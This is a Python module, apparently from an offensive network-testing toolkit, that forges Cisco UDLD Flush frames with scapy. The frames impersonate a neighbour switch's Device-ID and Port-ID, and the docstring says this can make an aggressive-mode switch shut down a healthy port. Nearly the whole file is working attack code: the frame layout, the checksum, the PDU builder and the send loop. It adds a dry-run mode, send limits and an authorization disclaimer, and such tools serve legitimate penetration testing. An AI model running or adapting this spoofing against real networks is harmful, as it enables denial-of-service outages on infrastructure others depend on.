"""UDLD spoofing: send a Flush message that claims a neighbour's identity, on a link you control.

UDLD (Cisco, RFC 5171) runs on each link. Neighbours exchange Probe messages that carry each
device's ID, port ID and the IDs it has heard, and a Flush message tells the neighbour to drop
what it has cached about this device. A switch that runs UDLD in aggressive mode can then
report the link as unidirectional and shut the port down, even though the link is healthy.

This module sends Flush messages from the operator's port, with a Device-ID and Port-ID the
operator chooses (usually the neighbour's). It does not send Probe or Echo messages: RFC 5171
does not specify how the ID pairs inside the Echo TLV are encoded, and the Echo TLV is required
in Probe messages. Keeping a broken link up therefore is not implemented here.

Frame layout (RFC 5171 section 6): Ethernet 802.3 to 01:00:0c:cc:cc:cc, LLC AA AA 03, SNAP with
OUI 00:00:0c and protocol 0x0111, then the UDLD PDU. The PDU header is version (3 bits, value 1)
and opcode (5 bits, Flush = 3) in the first octet, flags in the second, and a 16-bit checksum.
TLVs follow: type (16 bits), length (16 bits, counting type and length), value.

The module does not check whether the switch accepts the message. The effect is observed on the
switch: UDLD state and the port's status after the run.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Dot3, Raw, sendp
from scapy.layers.l2 import LLC, SNAP
from scapy.packet import Packet

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

UDLD_DEST_MAC = "01:00:0c:cc:cc:cc"
UDLD_SNAP_OUI = 0x00000C
UDLD_SNAP_PID = 0x0111
UDLD_VERSION = 1
OPCODE_FLUSH = 0x03
TLV_DEVICE_ID = 0x0001
TLV_PORT_ID = 0x0002
TLV_MESSAGE_INTERVAL = 0x0004
MAX_ID_LENGTH = 64
MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class UdldFlushConfig:
    iface: str                          # operator interface, on the link under test
    device_id: str                      # Device-ID to claim, usually the neighbour's (required)
    port_id: str                        # Port-ID to claim, usually the neighbour's port (required)
    message_interval: int = 15          # seconds between the neighbour's probes, 1 to 255
    source_mac: str = ""                # Ethernet source; empty = this interface's MAC
    count: int = 3                      # Flush messages to send
    interval: float = 1.0               # seconds between messages
    dry_run: bool = False               # build messages but do not send them

    def __post_init__(self) -> None:
        validate_id(self.device_id, "Device-ID")
        validate_id(self.port_id, "Port-ID")
        if not 1 <= self.message_interval <= 255:
            raise ValueError("The message interval must be between 1 and 255 seconds.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class UdldFlushStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def validate_id(value: str, label: str) -> str:
    """Return `value` if it is 1 to 64 printable ASCII characters, else raise ValueError."""
    if not value:
        raise ValueError(f"{label} is required.")
    if len(value.encode("ascii", "replace")) > MAX_ID_LENGTH or not all(32 <= ord(c) < 127 for c in value):
        raise ValueError(f"{label} must be 1 to {MAX_ID_LENGTH} printable ASCII characters.")
    return value


def udld_checksum(pdu: bytes) -> int:
    """RFC 5171 checksum: one's complement of the one's complement sum over the PDU's 16-bit words.

    For an odd length the last byte is the low 8 bits of an extra word, as the RFC states.
    Computed over a PDU whose checksum field is already filled in, the result is 0.
    """
    total = 0
    for i in range(0, len(pdu) - 1, 2):
        total += (pdu[i] << 8) | pdu[i + 1]
    if len(pdu) % 2:
        total += pdu[-1]
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def tlv(tlv_type: int, value: bytes) -> bytes:
    """Type (16 bits), length (16 bits, counting type and length), value."""
    return struct.pack(">HH", tlv_type, 4 + len(value)) + value


def build_flush_pdu(device_id: str, port_id: str, message_interval: int) -> bytes:
    """UDLD Flush PDU: header with version 1 and opcode 3, then Device-ID, Port-ID and message interval."""
    body = (
        tlv(TLV_DEVICE_ID, device_id.encode("ascii"))
        + tlv(TLV_PORT_ID, port_id.encode("ascii"))
        + tlv(TLV_MESSAGE_INTERVAL, bytes([message_interval]))
    )
    header = bytes([(UDLD_VERSION << 5) | OPCODE_FLUSH, 0x00, 0x00, 0x00])
    pdu = header + body
    checksum = udld_checksum(pdu)
    return pdu[:2] + struct.pack(">H", checksum) + pdu[4:]


def build_flush_frame(source_mac: str, device_id: str, port_id: str, message_interval: int) -> Packet:
    """802.3 frame with LLC, SNAP and the UDLD Flush PDU, from `source_mac`."""
    return (
        Dot3(src=normalize_unicast_mac(source_mac), dst=UDLD_DEST_MAC)
        / LLC(dsap=0xAA, ssap=0xAA, ctrl=3)
        / SNAP(OUI=UDLD_SNAP_OUI, code=UDLD_SNAP_PID)
        / Raw(load=build_flush_pdu(device_id, port_id, message_interval))
    )


def run_udld_flush(
    config: UdldFlushConfig,
    stop_event: threading.Event,
    on_progress: Callable[[UdldFlushStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> UdldFlushStats:
    """Send `count` Flush messages claiming the configured identity, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)

    if config.dry_run:
        stats = UdldFlushStats(
            source_mac=mac,
            status=(
                f"Dry run: would send {config.count} UDLD Flush message(s) claiming {config.device_id} / "
                f"{config.port_id}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    stats = UdldFlushStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(
            build_flush_frame(mac, config.device_id, config.port_id, config.message_interval),
            iface=config.iface,
            verbose=False,
        )
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} Flush message(s) claiming {config.device_id} / {config.port_id}. "
        "Check the UDLD state and the port status on the switch."
    )
    on_progress(replace(stats))
    return stats
